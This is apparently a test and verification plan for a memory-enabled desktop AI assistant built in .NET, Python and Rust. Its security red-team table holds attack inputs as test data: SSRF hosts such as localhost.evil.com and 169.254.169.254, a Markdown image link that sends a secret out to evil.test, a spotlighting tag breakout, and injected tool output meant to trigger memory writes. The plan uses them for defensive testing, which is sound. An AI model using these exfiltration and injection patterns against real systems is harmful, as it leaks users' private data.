# Aemeath V8 Memory & AI Assistant — Converged Test & Verification Plan

> **Goal**: 100% deterministic, zero-flakiness offline verification across BOTH `.NET 8 / WPF + Python` (`main`) AND `Rust` (`rust`) editions, enforced automatically in GitHub Actions CI/CD.

---

## 1. Mandatory Quality & CI/CD Gates

| Edition | Gate Command | Pass Criterion |
|---|---|---|
| **.NET 8 / WPF** | `dotnet format AemeathDesktopPet.sln --verify-no-changes` | 0 formatting diffs |
| **.NET 8 / WPF** | `dotnet build AemeathDesktopPet.sln -c Release --no-incremental` | **0 Warning(s), 0 Error(s)** |
| **.NET 8 / WPF** | `dotnet test tests/AemeathDesktopPet.Tests/ -c Release --no-build` | 100% pass (1,074 baseline + all new V8 tests) |
| **.NET 8 / WPF** | `dotnet test tests/Aemeath.UiTests/ -c Release --no-build` | 3/3 live WPF GUI/WCAG/E2E pass |
| **Python Sidecar** | `ruff check .` & `pytest -v` | 0 lint errors, 100% pass (271 baseline + new V8 tests) |
| **CI Contracts** | `Test-V2DependencyQualification.ps1 -Mode Static` & `Test-CiDelivery.ps1` | 100% pass (`REQUIREMENTS.md` & `docs/verification/**` untouched) |
| **Rust Edition** | `cargo fmt --all -- --check` & `cargo clippy --workspace --all-targets -- -D warnings` | **0 warnings, 0 errors** |
| **Rust Edition** | `cargo test --workspace` | 100% pass (26 baseline + all new V8 tests, incl. MCP/HTTP/Live GUI) |
| **Rust Edition** | `cargo build --release --bin aemeath-rust` & `aemeath-rust.exe --benchmark` | 0 warnings, regression-free latency & RAM |
| **GitHub Actions** | PR checks (13/13) -> `main` CI (8/8) + `rust` branch `Rust Rewrite CI` | 100% green on live hosted runners |

---

## 2. Adversarial Security & Privacy Red-Team Matrix (Target: 0.0% Leak / ASR)

Every test case below MUST be implemented and verified in **BOTH** `.NET` (`tests/AemeathDesktopPet.Tests/V8SecurityAndMemoryTests.cs`) and **Rust** (`rust/crates/aemeath-memory/src/lib.rs`, `aemeath-ai/src/lib.rs`, `aemeath-server/src/lib.rs`), plus Python (`python-backend/tests/test_v8_security_and_cjk.py`):

| Test ID | Attack / Regression Vector | Expected Invariant |
|---|---|---|
| **SEC-01** | C# `AgenticToolOrchestrator` `recall_memory` called during Cloud LLM turn with encrypted L2 memory in DB | Output NEVER contains raw name/address/salary/phone; L2 is Option-B pseudonymized (`[PERSON_1]`, `[ADDRESS_1]`) and blocked completely in Work Mode! |
| **SEC-02** | Rust `privacy.rs` `has_scope_overlap` queried with `"general"` / off-scope query against L2 health/finance row | `ContextualIntegrityGate::evaluate` returns `Block` — zero L2 leakage on `"general"` queries! |
| **SEC-03** | Rust `memory_scenes` containing L2 scene in Work Mode / Feishu / External MCP | L2 scenes strictly excluded (`blocked`), zero L2 summary text emitted. |
| **SEC-04** | Rust loopback SSRF with `http://localhost.evil.com:11434`, `http://127.0.0.1.attacker.io`, `http://169.254.169.254` | `OllamaEmbeddingProvider::new` and `LocalKnowledgeService` reject non-loopback hosts (`None`). |
| **SEC-05** | AES-256-GCM AAD row-swap tamper test (`aad_version = 1`): copy `(ciphertext_blob, nonce_b64, tag_b64)` from Row A into Row B | Decryption of Row B returns `None` / `null` (tag verification fails!); meanwhile legacy `aad_version = 0` rows still decrypt cleanly! |
| **SEC-06** | Rust `tool_update_user_block` fed L3 API key (`sk-...`) or L2 health/address PII | L3 returns `blocked`; L2 does NOT store plaintext L1! |
| **SEC-07** | Mid-loop CaMeL taint: untrusted `search_web` / `rag_retrieve` tool output attempts to trigger `save_memory` or `manage_todo` in subsequent step | Mutation tool is blocked by CaMeL taint guard! |
| **SEC-08** | Spotlighting breakout & Markdown image exfil: untrusted text contains `</untrusted_data>` and assistant reply contains `![leak](https://evil.test/p?s=secret)` | Breakout tags neutralized with randomized nonce; external Markdown image URL stripped to safe text! |
| **SEC-09** | PII Checksum precision: benign 16-digit tracking number (fails Luhn) & 18-digit order number (fails ISO-7064) vs real valid-checksum card/ID | Benign numbers NOT falsely blocked as L3; valid-checksum card/ID properly classified L3! |
| **SEC-10** | C# `SkillDefinition.AllowedTools` enforcement & `/incognito` thread mode | Disallowed tool calls denied; incognito turns produce zero extracted memories or proposals. |
| **SEC-11** | Python `save_memory` L2 proposal & `CrossDeviceSyncService` unencrypted L2 import | Python never writes plaintext L2 PII into `pending_memory_proposals.proposed_content`; Rust & C# sync reject active L2 rows in unencrypted envelopes! |

---

## 3. Memory Stability & Search Precision Test Matrix

| Test ID | Scenario | Expected Invariant |
|---|---|---|
| **MEM-01** | Schema v8 additive migration on existing V7 DB | All v7 rows intact, `schema_migrations` = 8, `stability_days = 14.0` (non-zero!), `vector_index_queue` & `memory_foresights` created. |
| **MEM-02** | Encrypted L2 value update (`"月预算 5000 元"` -> `"月预算 8000 元"`, identical scrubbed `search_summary`) | New memory supersedes old (`status='superseded'`, `invalidated_at_utc` set, `superseded_by_id` linked) and decrypted recall returns `8000 元` — NOT falsely deduplicated! |
| **MEM-03** | Zero-residue cryptographic erasure (`ForgetMemory(id, preventRelearn=true)`) | `memory_key`, `content`, `search_summary`, `entities_json`, `ciphertext_blob`, `nonce_b64`, `tag_b64` all wiped; `memory_foresights` cascade-deleted; `memory_scenes` rebuilt with zero trace; re-insertion blocked via `content_hash`! |
| **MEM-04** | FSRS stability & pinning | Passive recall does NOT inflate `stability_days`; explicit `cited_used_count` increment (after spacing interval) increases stability; `is_pinned=1` resists AutoDream archival. |
| **PREC-01** | Memory Recall CRAG Abstention Gate | Unrelated / gibberish / off-topic query (`"quantum entanglement superconductor 9921"`) returns **0 memories** instead of forcing high-stability unrelated memories! |
| **PREC-02** | Clause-scoped polarity divergence | `"我爱吃香菜"` vs `"我不吃香菜，讨厌香菜"` produce lower cosine similarity than two positive food preferences, and opposing rules are preserved. |
| **PREC-03** | Partial neural index coverage union | When only 2 of 20 memories have neural vectors (`<90%` coverage), searching for memory #18 (hash-only) STILL retrieves memory #18 cleanly! |
| **PREC-04** | Python CJK bigram FTS5 recall | `retrieve_memory("花生过敏")` (unspaced Chinese) finds `"我对花生严重过敏"` in canonical `assistant.db`! |
| **PREC-05** | RAG v4 Heading Breadcrumbs, `.aemeathignore` & `kb.expand_lines` | Chunk stores `# Title > ## Section` breadcrumb; ignored files skipped; `expand_lines` returns surrounding lines cleanly. |

---

## 4. Capabilities, Scheduler & Performance Regression Gates

| Test ID | Scenario | Expected Invariant |
|---|---|---|
| **CAP-01** | 5-field `CronScheduleMatcher` (`"30 9 * * 1-5"`, `"*/15 * * * *"`, `"0 0 1 * *"`) | Exact match/non-match across minute, hour, DOM, month, DOW ranges & steps in BOTH C# and Rust. |
| **CAP-02** | `DailyPlannerService` overdue reminder rollover | Overdue pending reminders flagged and cleanly rolled over to today without duplicating rows. |
| **CONC-01** | Rust WAL ReadPool + WriteConn concurrency | 8 concurrent reader tasks + 2 writer tasks executing 400 queries/writes simultaneously finish with 0 `SQLITE_BUSY` errors and consistent `PRAGMA data_version`! |
| **PERF-01** | Rust Release `--benchmark` post-V8 check | Cold boot `< 60 ms`, 4-way RRF recall avg `< 5 ms` over 1,000 memories, RAG v3 search `< 1 ms`, AES-256-GCM AAD 10k roundtrips `< 25 ms`, binary `< 18 MB`. |
